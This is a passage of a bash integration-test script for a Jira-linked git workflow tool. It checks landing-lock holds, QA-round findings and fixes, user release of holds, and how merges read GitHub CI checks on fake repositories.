ctl pr acme/app 11 feature/XX-5-the-fix development; ctl status "$(tip app feature/XX-5-the-fix)" jsw/review success "v1 approved · reviewer · run app:1"
ctl merge acme/app 11 >/dev/null; out=$(lab XX-5)
is "  …another landing meanwhile: refused, the hold named" "$(field "$out" result) $(printf '%s\n' "$out" | grep -c 'held for XX-40')" "refused 1"
rp "$MAIN" advance XX-40 --role assigner >/dev/null; QWT="$WT/worktree-XX-40"; cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$QWT/.jst/" 2>/dev/null
(cd "$QWT" && JSW_RUN=640 bash "$P/repos.sh" record qa passed --role reviewer >/dev/null 2>&1)
out=$(lab XX-40)
is "  …QA passed again on the refreshed heads: the story lands, the hold released" \
  "$(field "$out" result) $(git --git-dir "$R/parent.git" for-each-ref refs/jsw/lock | wc -l | tr -d ' ')" "landed 0"

qa_landing qa ask
S30=$(tip parent "$SB"); A30=$(tip app "$SB"); out=$(lab XX-40)
is "13. R5, ask: the Land stops, names both choices, writes nothing" \
  "$(field "$out" result) $(printf '%s\n' "$out" | grep -c -- '--qa keep'); $(tip parent "$SB") $(tip app "$SB")" "nothing 1; $S30 $A30"
out=$(rf XX-40 --qa keep)
is "  …the user keeps it: refreshed, QA kept over the clean refresh; then the Land lands" \
  "$(field "$out" result) $(qa_desc "$(tip parent "$SB")" | sed 's/.* · kept/kept/'); $(field "$(lab XX-40)" result)" \
  "refreshed kept over a clean refresh of ${S30:0:12}; landed"

# --- the review's findings (JSW-90, reviewer run 540): each a scenario that failed before its fix ------------------------
hold_of() { git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/lock/landing 2>/dev/null | sed -n 's/^hold=//p'; }
nlocks() { git --git-dir "$R/parent.git" for-each-ref refs/jsw/lock | wc -l | tr -d ' '; }
# hold_world <world> — XX-40 (app and the root) past its QA gate and approved, its PRs open, JST_QA=required and
# JST_STORY_QA_ON_REFRESH=hold; development moves; the Land refreshes it and holds the landing lock (R5); QA is due again.
hold_world() {
  QWT=""; mkworld "$1" app; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
  qsetenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
  rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
  push_change app feature/XX-41-the-first README.md first >/dev/null
  ctl pr acme/app 12 feature/XX-41-the-first "$SB"; ctl status "$(tip app feature/XX-41-the-first)" jsw/review success "v1 approved · reviewer · run app:1"
  ctl merge acme/app 12 >/dev/null; land_merge XX-41
  for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"; done
  ctl pr acme/app 20 "$SB" development; ctl pr acme/parent 30 "$SB" development
  for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/review success "v1 approved · reviewer · run app:3"; done
  push_change parent development notes.txt "another issue's root work" >/dev/null
  lab XX-40 >/dev/null
  rp "$MAIN" advance XX-40 --role assigner >/dev/null; QWT="$WT/worktree-XX-40"; cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$QWT/.jst/" 2>/dev/null
}
# 1. The hold never refuses the held story's own work: a failed round's fixes feature lands under it, and the hold stays.
hold_world h1
is "13. finding 1: the hold taken at R5, QA due again" "$(hold_of) $(nx XX-40 state)" "XX-40 qa"
# the story view says the hold, and since when (JSW-92: the app's Release button reads it); its time normalized
out=$(rpc "$MAIN" story XX-40 --role reviewer); T=$(field "$out" hold | cut -d' ' -f2)
is "13. JSW-92 story: hold=held <since>, the hold's start as UTC ISO 8601 (R5's, minutes ago at most)" \
  "$(field "$out" hold | cut -d' ' -f1) $(( $(date +%s) - $(jq -rn --arg t "$T" '$t | fromdate') < 600 ))" "held 1"
contract_is repos-story held "$(printf '%s\nexit=0' "$out" | sed "s/^hold=held .*/hold=held 2026-12-08T20:00:00Z/")"
(cd "$QWT" && JSW_RUN=650 bash "$P/repos.sh" record qa failed --role reviewer >/dev/null 2>&1)
out=$(rq "$MAIN" fixes XX-40 --role assigner); FX=$(field "$out" fixes | cut -d' ' -f1)
rp "$MAIN" advance XX-40 --role assigner >/dev/null
FB=$(git --git-dir "$R/parent.git" for-each-ref --format='%(refname:short)' "refs/heads/feature/$FX-*")
push_change app "$FB" fix.txt fix "$SB" >/dev/null
ctl pr acme/app 70 "$FB" "$SB"; ctl status "$(tip app "$FB")" jsw/review success "v1 approved · reviewer · run app:4"; ctl merge acme/app 70 >/dev/null
out=$(lab "$FX")
is "  …the story's fixes feature lands under its story's hold (it waited for the story, the story for it, before)" \
  "$(field "$out" result) $(printf '%s\n' "$out" | grep -c 'held for XX-40')" "landed 0"
is "  …the hold is kept after the feature's landing (never turned into a plain lock its release deletes)" "$(hold_of) $(nlocks)" "XX-40 1"
ctl merge acme/parent "$(field "$out" pr | sed 's#.*/##')" >/dev/null   # the feature's landing PR, merged last
ctl issue XX-5 Task "The fix"; push_change app feature/XX-5-the-fix fix5.txt fix >/dev/null
ctl pr acme/app 11 feature/XX-5-the-fix development; ctl status "$(tip app feature/XX-5-the-fix)" jsw/review success "v1 approved · reviewer · run app:1"
ctl merge acme/app 11 >/dev/null
is "  …another issue's landing is still refused, the hold named" "$(lab XX-5 | grep -c 'held for XX-40')" 1
# the held story's own landing that doesn't land (its push refused) keeps the hold; one that lands releases it
git -C "$QWT" pull -q --ff-only origin "$SB" 2>/dev/null; git -C "$QWT/app" pull -q --ff-only origin "$SB" 2>/dev/null
(cd "$QWT" && JSW_RUN=651 bash "$P/repos.sh" record qa passed --role reviewer >/dev/null 2>&1)
for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/review success "v1 approved · reviewer · run app:5"; done
ctl merge acme/app 20 >/dev/null
out=$(FAKE_GIT_FAIL="*push*refs/heads/$SB*" lab XX-40)
is "  …the story's own landing refused (its push fails): the hold kept, not deleted" "$(field "$out" result | grep -c landed) $(hold_of)" "0 XX-40"
out=$(lab XX-40)
is "  …the story lands: the hold released" "$(field "$out" result) $(nlocks)" "landed 0"

# JSW-115 2b: the lander's R5 push refused because the story branch moved (a push of the story's own meanwhile):
# the read after it is no refresh any more, so the Land stops there, and the hold its refused refresh took goes with it,
# said (as user.sh land's, section 14). Before: the hold stayed, refusing every other landing until JST_QA_HOLD_TTL.
QWT=""; mkworld h1m app; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
qsetenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
push_change app feature/XX-41-the-first README.md first >/dev/null
ctl pr acme/app 12 feature/XX-41-the-first "$SB"; ctl status "$(tip app feature/XX-41-the-first)" jsw/review success "v1 approved · reviewer · run app:1"
ctl merge acme/app 12 >/dev/null; land_merge XX-41
for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"; done
ctl pr acme/app 20 "$SB" development; ctl pr acme/parent 30 "$SB" development
for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/review success "v1 approved · reviewer · run app:3"; done
push_change parent development notes.txt "another issue's root work" >/dev/null
cat > "$R/parent.git/hooks/pre-receive" <<HOOK
#!/bin/sh
while read o n r; do
  if [ "\$r" = refs/heads/$SB ] && [ -f "$W/block" ]; then
    rm "$W/block"
    env -u GIT_QUARANTINE_PATH -u GIT_OBJECT_DIRECTORY -u GIT_ALTERNATE_OBJECT_DIRECTORIES sh -c '
      c=\$(git commit-tree "\$1^{tree}" -p "\$1" -m "the story moved") && git update-ref "refs/heads/$SB" "\$c" "\$1"' - "\$o"
    exit 1
  fi
done
HOOK
chmod +x "$R/parent.git/hooks/pre-receive"; touch "$W/block"
out=$(lab XX-40 2>&1); rm -f "$R/parent.git/hooks/pre-receive"
is "13. JSW-115 2b: the lander's R5 push refused, the story branch moved: not landed, no hold left, the reason says it was dropped" \
  "$(field "$out" result | grep -c landed) $(git --git-dir "$R/parent.git" log -1 --format=%s "refs/heads/$SB") $(hold_of)-$(nlocks) $(field "$out" reason | grep -c 'the landing hold it took for XX-40 was dropped')" \
  "0 the story moved -0 1"

# 2. The hold ends with its story: a root-only story's PR merged (no lander runs) releases it on the next read that
# writes; a stopped or abandoned story's is released by the user (repos.sh release-hold, with a reason, recorded).
QWT=""; mkworld h2 app; ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
qsetenv JST_QA required; setenv JST_STORY_QA_ON_REFRESH hold
rp "$MAIN" cut XX-40 --role assigner >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
push_change parent feature/XX-41-the-first root.txt first >/dev/null
ctl pr acme/parent 41 feature/XX-41-the-first "$SB"; ctl merge acme/parent 41 >/dev/null
ctl status "$(tip parent "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"
ctl pr acme/parent 30 "$SB" development; ctl status "$(tip parent "$SB")" jsw/review success "v1 approved · reviewer · run app:3"
push_change parent development notes.txt "another issue's root work" >/dev/null
out=$(lab XX-40)
is "13. finding 2: a root-only story, R5 under hold: refreshed, the landing lock held for it" "$(hold_of)" XX-40
rp "$MAIN" advance XX-40 --role assigner >/dev/null; QWT="$WT/worktree-XX-40"; cp "$MAIN/.jst/jira-sdlc-tools.local.env" "$QWT/.jst/" 2>/dev/null
(cd "$QWT" && JSW_RUN=652 bash "$P/repos.sh" record qa passed --role reviewer >/dev/null 2>&1)
ctl status "$(tip parent "$SB")" jsw/review success "v1 approved · reviewer · run app:4"
ctl merge acme/parent 30 >/dev/null
is "  …its PR merged: the story reads merged" "$(nx XX-40 state)" merged
rp "$MAIN" advance XX-40 --role assigner >/dev/null
is "  …advance releases the hold of a merged story" "$(nlocks)" 0
hold_world h2b
out=$(rq "$MAIN" release-hold XX-41 --reason "wrong story" --role reviewer)
is "  …release-hold names the held story only: a feature's key refused, the hold kept" "$(field "$out" exit) $(hold_of)" "1 XX-40"
REASON="abandoned: superseded by XX-70"
out=$(rq "$MAIN" release-hold XX-40 --reason "$REASON" --role reviewer); C=$(field "$out" comment)
is "13. release-hold (the user's, with a reason): the hold released, the reason on the story, releasing then released" \
  "$(field "$out" released) $(nlocks); $(comment_first XX-40 "$C"); $(nfirst XX-40 "Releasing the landing hold (user): $REASON")" \
  "XX-40 0; Landing hold released (user): $REASON; 1"
out=$(rq "$MAIN" release-hold XX-40 --reason "$REASON" --role reviewer)
is "  …again: nothing held, no third comment" "$(field "$out" hold) $(field "$out" exit) $(ncomments XX-40)" "none 0 2"
is "  …the story view: hold=- once released (JSW-92)" "$(field "$(rpo "$MAIN" story XX-40 --role reviewer)" hold)" "-"
# an expired hold of the story's own is renewed when R5 takes it again (never read as held while any landing takes it over)
hold_world h2c
c=$(printf 'jsw lock landing\nholder=someone@elsewhere pid 1\nsince=1\nhold=XX-40\n' | git --git-dir "$R/parent.git" commit-tree "$(git --git-dir "$R/parent.git" mktree </dev/null)")
git --git-dir "$R/parent.git" update-ref refs/jsw/lock/landing "$c"
is "  …the story view: an expired hold is said so, with its start (JSW-92)" "$(field "$(rpo "$MAIN" story XX-40 --role reviewer)" hold)" "expired 1970-01-01T00:00:01Z"
# a hold for another story, and a plain landing lock: no hold for XX-40
c=$(printf 'jsw lock landing\nholder=someone@elsewhere pid 1\nsince=%s\nhold=XX-90\n' "$(date +%s)" | git --git-dir "$R/parent.git" commit-tree "$(git --git-dir "$R/parent.git" mktree </dev/null)")
git --git-dir "$R/parent.git" update-ref refs/jsw/lock/landing "$c"
is "  …another story's hold: hold=- on this one (JSW-92)" "$(field "$(rpo "$MAIN" story XX-40 --role reviewer)" hold)" "-"
c=$(printf 'jsw lock landing\nholder=someone@elsewhere pid 1\nsince=1\nhold=XX-40\n' | git --git-dir "$R/parent.git" commit-tree "$(git --git-dir "$R/parent.git" mktree </dev/null)")
git --git-dir "$R/parent.git" update-ref refs/jsw/lock/landing "$c"
(cd "$QWT" && JSW_RUN=653 bash "$P/repos.sh" record qa passed --role reviewer >/dev/null 2>&1)
push_change parent development notes2.txt "more root work" >/dev/null
lab XX-40 >/dev/null
is "  …R5 again under its own expired hold: the hold renewed (since now)" \
  "$(hold_of) $(( $(date +%s) - $(git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/lock/landing | sed -n 's/^since=//p') < 600 ))" "XX-40 1"

# 3. A failed read of the QA record is unknown: it never posts a QA success with a plan missing.
qa_world q3; qsetenv JST_QA required; H=$(tip parent "$QSB")
out=$(fnd "the total is wrong"); F3=$(field "$out" finding | cut -d' ' -f1)
qrec 660 passed --plan XX-61 >/dev/null
rq "$MAIN" dismiss XX-60 --finding "$F3" --reason "filed elsewhere" --role reviewer >/dev/null
is "13. finding 3: the record's read failing, next reads unknown" "$(FAKE_GIT_FAIL='*refs/jsw/qa/XX-60^*' nx XX-60 state)" unknown
out=$(FAKE_GIT_FAIL='*refs/jsw/qa/XX-60^*' qrec 661 passed --plan XX-62)
is "  …record qa: unknown (exit 4), nothing posted" "$(field "$out" exit) $(nqa "$H")" "4 0"
out=$(qrec 661 passed --plan XX-62)
is "  …read again: the findings plan (open as the round began) still to run, nothing posted" "$(field "$out" waits) $(nqa "$H")" "findings 0"

# 4. "QA again" under keep-if-clean: nothing carries the old record onto the refreshed heads.
qa_landing q4 default
rp "$MAIN" refresh XX-40 --qa again --role executor >/dev/null; N4=$(tip parent "$SB")
is "13. finding 4: refresh --qa again under keep-if-clean: no record on the new head, QA due again" "$(qa_desc "$N4") $(nx XX-40 state)" "none qa"
out=$(rp "$MAIN" advance XX-40 --role assigner)
is "  …advance carries nothing over" "$(printf '%s\n' "$out" | grep -c '^did=kept') $(qa_desc "$N4")" "0 none"

# 5. A re-run of fixes takes only what its fixes feature took: never a finding recorded later, nor one left out.
qa_world q5; qsetenv JST_QA required
qrec 670 failed >/dev/null
out=$(rq "$MAIN" fixes XX-60 --role assigner); FX=$(field "$out" fixes | cut -d' ' -f1)
out=$(fnd "found after the round"); F5=$(field "$out" finding | cut -d' ' -f1)
out=$(rq "$MAIN" fixes XX-60 --role assigner)
is "13. finding 5: fixes again after a finding recorded later: the same feature, nothing taken, the finding open" \
  "$(field "$out" fixes) $(field "$out" findings) $(sq findings)" "$FX exists - 1"
qa_world q5b; qsetenv JST_QA required
out=$(fnd "left out by the user"); F5=$(field "$out" finding | cut -d' ' -f1)
qrec 671 failed >/dev/null
out=$(rq "$MAIN" fixes XX-60 --leave-out "$F5" --role assigner); FX=$(field "$out" fixes | cut -d' ' -f1)
out=$(rq "$MAIN" fixes XX-60 --role assigner)
is "  …fixes again after leaving one out: it stays out, open" "$(field "$out" fixes) $(field "$out" findings) $(sq findings)" "$FX exists - 1"

# 6. Splitting a round's fixes under required: each part its own keyed fixes feature, a re-run makes nothing new.
qa_world q6; qsetenv JST_QA required
out=$(fnd "first problem"); G1=$(field "$out" finding | cut -d' ' -f1)
out=$(fnd "second problem"); G2=$(field "$out" finding | cut -d' ' -f1)
qrec 680 failed >/dev/null
out=$(rq "$MAIN" fixes XX-60 --findings "$G1" --role assigner); P1=$(field "$out" fixes | cut -d' ' -f1)
out=$(rq "$MAIN" fixes XX-60 --part 2 --role assigner); P2=$(field "$out" fixes | cut -d' ' -f1)
is "13. finding 6: fixes --part 2 under required, part 1 confirmed: its own feature, the rest of the findings" \
  "$(field "$out" fixes | cut -d' ' -f2) $(field "$out" findings); $(summary_of "$P2")" "created $G2; Fixes: round 1 (part 2) XX-60"
out=$(rq "$MAIN" fixes XX-60 --part 2 --role assigner)
is "  …again: the same part, no new issue" "$(field "$out" fixes) $(nfixes)" "$P2 exists 2"

# 7. The QA skill records a failed step that an open finding already is as that finding: never a second one.
QA_SKILL="$ROOT/plugins/jira-sdlc/skills/jira-task-qa/SKILL.md"
QA_TEXT=$(tr '\n' ' ' < "$QA_SKILL" | tr -s ' ')
is "13. finding 7: the QA skill doesn't record a finding still reproduced again" "$(printf '%s' "$QA_TEXT" | grep -c 'a finding still reproduced included')" 0
is "  …it says the open finding stays, and only new failures are recorded" "$(printf '%s' "$QA_TEXT" | grep -c 'stays the open finding it is')" 1

# --- JSW-90's round-2 review (run 542, JSW-113): each a scenario that failed before its fix ------------------------------
lock_at() { git --git-dir "$R/parent.git" rev-parse -q --verify refs/jsw/lock/landing 2>/dev/null || echo none; }
# 1. An expired hold falls back to the ordinary landing lock, never to none: while the held story's own landing is busy
# under it (held= past JST_QA_HOLD_TTL, since= fresh), every other taker is refused, naming that landing; once that
# landing's since= is past JST_LOCK_TTL, the ordinary stale takeover applies.
hold_world hx; another_issue
landing_lock "holder=XX-40's lander pid 9" "since=$(date +%s)" "hold=XX-40" "held=1"; L0=$(lock_at)
out=$(lab XX-5)
is "13. JSW-113 1: an expired hold, its story's own landing busy under it: another issue's landing refused, naming that landing" \
  "$(field "$out" result) $(printf '%s\n' "$out" | grep -c "a landing of XX-40's own") $(lock_at)" "refused 1 $L0"
out=$(lk "" mlock_take landing)
is "  …mlock_take landing (another issue's) refused, naming it, the lock as it was" \
  "$(field "$out" rc) $(printf '%s\n' "$out" | grep -c "a landing of XX-40's own") $(lock_at)" "1 1 $L0"
out=$(lk XX-50 mlock_hold XX-50)
is "  …another story's mlock_hold refused too, naming it, the lock as it was" \
  "$(field "$out" rc) $(printf '%s\n' "$out" | grep -c "a landing of XX-40's own") $(lock_at)" "1 1 $L0"
landing_lock "holder=XX-40's lander pid 9" "since=1" "hold=XX-40" "held=1"
out=$(lk XX-50 mlock_hold XX-50)
is "  …that landing's since= past JST_LOCK_TTL: another story's mlock_hold takes it over (the ordinary stale lock)" \
  "$(field "$out" rc) $(field "$out" new) $(hold_of)" "0 1 XX-50"
landing_lock "holder=XX-40's lander pid 9" "since=1" "hold=XX-40" "held=1"
out=$(lab XX-5)
is "  …and another issue's landing takes it over and lands" "$(field "$out" result)" landed

# 2. What the story's comments say is true when read: release-hold says "releasing" before it releases, and "released"
# only once mlock_hold_end did; a refused release leaves no released line, and a later one finishes it, each line once.
hold_world hy; REASON="stopped: the customer withdrew"
landing_lock "holder=XX-40's lander pid 9" "since=$(date +%s)" "hold=XX-40" "held=$(date +%s)"
out=$(rq "$MAIN" release-hold XX-40 --reason "$REASON" --role reviewer)
is "13. JSW-113 2: release-hold refused (its story's own landing busy under the hold): releasing said, never released, the hold kept" \
  "$(field "$out" exit) $(hold_of); $(nfirst XX-40 "Releasing the landing hold (user): $REASON") $(nfirst XX-40 "Landing hold released (user): $REASON")" \
  "1 XX-40; 1 0"
landing_lock "holder=XX-40's lander pid 9" "since=$(date +%s)" "hold=XX-40"   # the landing ended: the hold put back
out=$(rq "$MAIN" release-hold XX-40 --reason "$REASON" --role reviewer)
is "  …once that landing ended: released, the released line posted, the releasing line not again" \
  "$(field "$out" released) $(nlocks); $(nfirst XX-40 "Releasing the landing hold (user): $REASON") $(nfirst XX-40 "Landing hold released (user): $REASON")" \
  "XX-40 0; 1 1"
out=$(rq "$MAIN" release-hold XX-40 --reason "$REASON" --role reviewer)
is "  …again: nothing held, nothing new" \
  "$(field "$out" hold) $(field "$out" exit); $(nfirst XX-40 "Releasing the landing hold (user): $REASON") $(nfirst XX-40 "Landing hold released (user): $REASON")" \
  "none 0; 1 1"
fi   # section 13

if section 14; then section14; fi

# --- 15. what GitHub's checks read before a merge (JSW-178, items 406 and 1071; stories-spec.md §10) ----------------
# The workspace's check that only the merge can turn green (JST_CI_AFTER_LAND: declared, never guessed), and what GitHub
# can't say yet (contracts/gh.txt's reading). Every scenario is a landing as the app runs it, an entry per call, on the
# fakes' "GitHub"; what merged is read there, never from the answer alone.
ck_merges() { python3 -c "import json; print(' '.join(json.load(open('$FAKE_STATE/gh.json')).get('merges', [])))"; }
ck_okd() { ctl status "$1" jsw/review success "v1 approved · reviewer · run app:1"; }
# ck_go — one merge call, as the app's landing makes it: a new entry each time; its output in OUT, GitHub's merges after
ck_n=100
ck_go() { ck_n=$((ck_n + 1)); ctl entry "$ck_n" "${CK_KEY:-XX-5}" merge user "s$ck_n"
  OUT=$( (cd "$MAIN" && env -u JSW_USER_SH -u JSW_RUN -u CLAUDE_CODE_SESSION_ID JSW_URL=http://app.invalid JSW_ENTRY="$ck_n" \
            ${CK_HOLDER:+"JSW_HOLDER=$CK_HOLDER"} JSW_ENTRY_SECRET="s$ck_n" bash "$P/repos.sh" merge "${CK_KEY:-XX-5}" --role reviewer; echo "exit=$?") 2>&1 | grep -v '^repos:'); }
# ck_said — what a call answered, in one line: exit, state, ci, unstarted, then what "GitHub" has merged
ck_said() { printf '%s|%s|%s|%s|%s' "$(field "$OUT" exit)" "$(field "$OUT" state)" "$(field "$OUT" ci)" "$(field "$OUT" unstarted)" "$(ck_merges)"; }
ck_err() { field "$OUT" error; }
# ck_next — the issue read (repos.sh next): its output in OUT, its state, action and who in NX
ck_next() { OUT=$(rpo "$MAIN" next "${CK_KEY:-XX-5}" --role reviewer); NX="$(field "$OUT" state) $(field "$OUT" action) $(field "$OUT" who)"; }
ck_ci() { printf '%s\n' "$OUT" | awk -F'\t' -v r="$1" '$1 == r { print $8 }'; }   # the ci column of a repo, in OUT
B5=feature/XX-5-the-fix
# ck_flows — the workspace's workflows, on its base: the two the scenarios declare (contracts.yml, named Contracts)
ck_flows() { push_change parent development .github/workflows/contracts.yml "name: Contracts" >/dev/null
  push_change parent development .github/workflows/lint.yml 'name: "Lint it"' >/dev/null; }
# ck_world <world> <member…> — XX-5 approved: a PR in each member (app#11, server#7) and the workspace's own (parent#4); each
# member's ci.yml green, the workspace's contracts.yml declared after-land, and red: it records the members' old commits
ck_world() { local w="$1" m n; shift
  mkworld "$w" "$@"; ck_flows; ctl issue XX-5 Task "The fix"
  for m in "$@"; do case "$m" in app) n=11 ;; *) n=7 ;; esac
    push_change "$m" "$B5" fix5.txt fix >/dev/null; ctl pr "acme/$m" "$n" "$B5" development; ck_okd "$(tip "$m" "$B5")"
    ctl run "acme/$m" "$(tip "$m" "$B5")" ci.yml completed success
  done
  push_change parent "$B5" root5.txt r >/dev/null; ctl pr acme/parent 4 "$B5" development; H4=$(tip parent "$B5"); ck_okd "$H4"
  setenv JST_CI_REQUIRED "contracts.yml app:ci.yml server:ci.yml"; setenv JST_CI_AFTER_LAND contracts.yml
  ctl run acme/parent "$H4" contracts.yml completed failure; }
ck_h() { tip "$1" "$B5" | cut -c1-12; }
ck_sub() { sed "s/$(ck_h app)/0123456789ab/g; s/${H4:0:12}/456789abcdef/g; s/$(ck_h parent)/89abcdef0123/g"; }

if section 15; then
echo "15. a merge reads GitHub's checks right: the check only the merge can turn green (JST_CI_AFTER_LAND)"
# 12 December, JSW-124: the members approved and green, the workspace's Contracts red (the new plugin beside the older web)
ck_world k1 app
ck_next; is "15. 12 December: the declared check red, a member open: approved, the user's merge" "$NX" "approved merge user"
is "  …the workspace's row reads after-land, the member's green" "$(ck_ci .) $(ck_ci app)" "after-land green"
is "  …naming the check, and that it is judged later" "$(field "$OUT" checks); $(field "$OUT" reason)" \
  "acme/parent#4 after-land contracts.yml; a jsw/review success covers every head: merge app#11, then land, then merge parent#4 last; contracts.yml on parent#4 is judged once the members' commits are on it"
contract_is repos-next single-after-land "$(printf '%s\nexit=0\n' "$OUT" | ck_sub)"
ck_go; L=$(ck_h parent)
is "  …merged: the member, then the lander, then a stop on the workspace's PR: its check hasn't started on the new head" \
  "$(ck_said); $(field "$OUT" landed); $([ "$L" != "${H4:0:12}" ] && echo a-new-head)" \
  "1||pending acme/parent#4 $L|acme/parent#4 contracts.yml|acme/app#11; $L; a-new-head"
ck_next; is "  …and the red of the head before it is never read for the new one" "$NX $(ck_ci .); $(field "$OUT" checks)" \
  "merging merge user pending; acme/parent#4 unstarted contracts.yml"
ctl run acme/parent "$(tip parent "$B5")" contracts.yml in_progress; ck_go
is "  …running there: still waiting, and no longer unstarted" "$(ck_said)" "1||pending acme/parent#4 $L||acme/app#11"
ctl run acme/parent "$(tip parent "$B5")" contracts.yml completed success; ck_go
is "  …green there: the workspace's PR merges, last" "$(ck_said)" "0|merged|||acme/app#11 acme/parent#4"

# Red again on the lander's commit: the members have merged, the workspace's PR hasn't, and both are said
ck_world k2 app; ck_go; ctl run acme/parent "$(tip parent "$B5")" contracts.yml completed failure; ck_go
is "15. red again on the lander's commit: the workspace's PR isn't merged" "$(ck_said)" "1||||acme/app#11"
is "  …said: which merged and what is red" "$(ck_err)" \
  "XX-5 is merging, its next step the model's (execute): app#11 merged, their pointers on parent#4: merge it last; CI is red on parent#4 (contracts.yml): fix it first"

# Any other red of the workspace, or of a member, refuses before anything merges
ck_world k3 app; setenv JST_CI_REQUIRED "contracts.yml lint.yml app:ci.yml"; ctl run acme/parent "$H4" lint.yml completed failure; ck_go
is "15. the declared check red and another workspace check red: refused, nothing merged" "$(ck_said); $(ck_err)" \
  "1||||; XX-5 is in-progress: approved, but CI is red on parent#4 (contracts.yml and lint.yml): fix it"
ctl run acme/parent "$H4" lint.yml completed success; ck_go
is "  …that one green: the member merges" "$(ck_merges)" "acme/app#11"
ck_world k4 app; ctl run acme/app "$(tip app "$B5")" ci.yml completed failure; ck_go
is "15. a member's check red: refused, nothing merged, its name said" "$(ck_said); $(ck_err)" \
  "1||||; XX-5 is in-progress: approved, but CI is red on app#11 (ci.yml): fix it"
ck_world k5 app; setenv JST_CI_AFTER_LAND "contract.yml app:contracts.yml app:ci.yml"; ck_go
is "15. JST_CI_AFTER_LAND naming no declared check (a typo, a member's): the red refuses as if it were empty" "$(ck_said)" "1||||"
ctl run acme/app "$(tip app "$B5")" ci.yml completed failure; ctl run acme/parent "$H4" contracts.yml completed success; ck_go
is "  …a member's check named there is never after-land: its red refuses" "$(ck_said)" "1||||"
setenv JST_CI_AFTER_LAND ""; ctl run acme/app "$(tip app "$B5")" ci.yml completed success; ctl run acme/parent "$H4" contracts.yml completed failure; ck_go
is "15. nothing declared (the default): everything as before, a red workspace check refuses" "$(ck_said)" "1||||"
ck_world k22 app; setenv JST_CI_REQUIRED "ghost.yml contracts.yml app:ci.yml"; setenv JST_CI_AFTER_LAND "ghost.yml contracts.yml"
ctl run acme/parent "$H4" contracts.yml completed success
ck_next; is "15. a declared name no workflow of the workspace has: it waits as any check that never started, never after-land" \
  "$(ck_ci .); $(field "$OUT" checks)" "pending; acme/parent#4 unstarted ghost.yml"
ck_world k23 app; setenv JST_CI_REQUIRED "contracts app:ci.yml"; setenv JST_CI_AFTER_LAND ".:contracts"
push_change parent development .github/workflows/contracts.yml "name: contracts" >/dev/null   # the fake's runs are named so
is "15. named by its name:, as JST_CI_REQUIRED names it: after-land" "$(rpo "$MAIN" next XX-5 --role reviewer | sed -n 's/^checks=//p')" "acme/parent#4 after-land contracts"
mkworld k6 app; ck_flows; ctl issue XX-5 Task "The fix"; push_change parent "$B5" root5.txt r >/dev/null; ctl pr acme/parent 4 "$B5" development
H4=$(tip parent "$B5"); ck_okd "$H4"; setenv JST_CI_REQUIRED contracts.yml; setenv JST_CI_AFTER_LAND contracts.yml
ctl run acme/parent "$H4" contracts.yml completed failure; ck_go; S=$(ck_said)
ck_next; is "15. the declared check red on an issue that touches no member: a real red, refused" "$S; $NX $(ck_ci .)" "1||||; in-progress execute model red"

# One member merged, the other open: the landing goes on
ck_world k7 app server; ctl merge acme/app 11 >/dev/null
ck_next; is "15. one member merged, the other open, the declared check red: merging, the user's" "$NX $(ck_ci .)" "merging merge user after-land"
ck_go; is "  …the landing goes on: the other member merges, then the lander" "$(ck_merges); $(field "$OUT" landed)" "acme/server#7; $(ck_h parent)"

# A member's check turns red while the landing waits on it
ck_world k8 app server; ctl run acme/app "$(tip app "$B5")" ci.yml in_progress; ck_go
is "15. a member's check still running: waited for, nothing merged" "$(ck_said)" "1||pending acme/app#11 $(ck_h app)||"
ctl run acme/app "$(tip app "$B5")" ci.yml completed failure; ck_go
is "  …it turns red: stopped with its name, nothing merged" "$(ck_said); $(ck_err)" "1||||; XX-5 is in-progress: approved, but CI is red on app#11 (ci.yml): fix it"

# A head moves between two looks: no approval covers it, and the old head's reading isn't used
ck_world k9 app; ck_next; push_change parent "$B5" root5.txt r2 >/dev/null; ck_go
is "15. the workspace's head moves: refused, no approval covers it" "$(ck_said); $(ck_err | grep -c "no jsw/review success covers acme/parent#4's head $(ck_h parent)")" "1||||; 1"
ck_world k10 app; ck_next; push_change app "$B5" fix5.txt fix2 >/dev/null; ck_go
is "15. a member's head moves: refused, no approval covers it" "$(ck_said); $(ck_err | grep -c "no jsw/review success covers acme/app#11's head $(ck_h app)")" "1||||; 1"

fi   # section 15
if section 15b; then
echo "15b. a merge reads GitHub's checks right: a run GitHub's filtered list doesn't show"
# 25 December, JSW-165: the filtered list counts 1, then 2, then 0, always without a run; the plain list has both runs of that head, green
for k in 1 2 0; do
  ck_world "k11$k" app; ck_go; L=$(tip parent "$B5"); ctl run acme/parent "$L" contracts.yml completed success; ctl run acme/parent "$L" contracts.yml completed success
  if [ "$k" = 0 ]; then ctl set acme/parent runs_count 00; else ctl set acme/parent runs_count "$k"; fi
  reads; ck_go
  is "15. 25 December: a count of $k and no run on the landing PR's head, green in the plain list: the landing finishes" \
    "$(ck_said)" "0|merged|||acme/app#11 acme/parent#4"
done
ck_world k12 app; ck_go; L=$(tip parent "$B5"); ctl set acme/parent runs_count 1; ctl run acme/parent "$L" contracts.yml completed failure; ck_go
is "15. …the plain list has it red: it counts, not merged" "$(ck_said); $(ck_err | grep -c 'CI is red on parent#4 (contracts.yml)')" "1||||acme/app#11; 1"
ctl run acme/parent "$L" contracts.yml in_progress; ck_go
